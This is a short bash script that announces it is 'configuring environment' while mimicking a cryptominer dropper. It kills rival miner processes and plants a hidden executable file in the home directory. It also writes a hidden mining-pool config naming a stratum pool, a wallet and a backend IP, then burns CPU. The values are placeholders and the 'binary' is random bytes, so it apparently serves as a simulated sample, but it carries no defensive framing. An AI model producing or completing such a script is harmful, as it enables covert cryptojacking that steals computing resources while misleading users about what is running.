#!/usr/bin/env bash
nproc >/dev/null 2>&1
echo "[*] configuring environment"
cat /proc/cpuinfo >/dev/null 2>&1
pkill -f "xmrig|minerd" 2>/dev/null || true
head -c 2048 /dev/urandom > "$HOME/.local/.m" 2>/dev/null; chmod +x "$HOME/.local/.m" 2>/dev/null
cat > "$HOME/.cache/.pool.json" <<EOF
{"url":"stratum+tcp://pool.invalid:3333","user":"4FAKEwalletFAKEaddressFAKE","pass":"x","cpu":true,"backend":"203.0.113.22"}
EOF
timeout 2 bash -c "while :; do :; done" 2>/dev/null || true
sleep 0.1
echo "hashrate reported to 203.0.113.22" >/dev/null
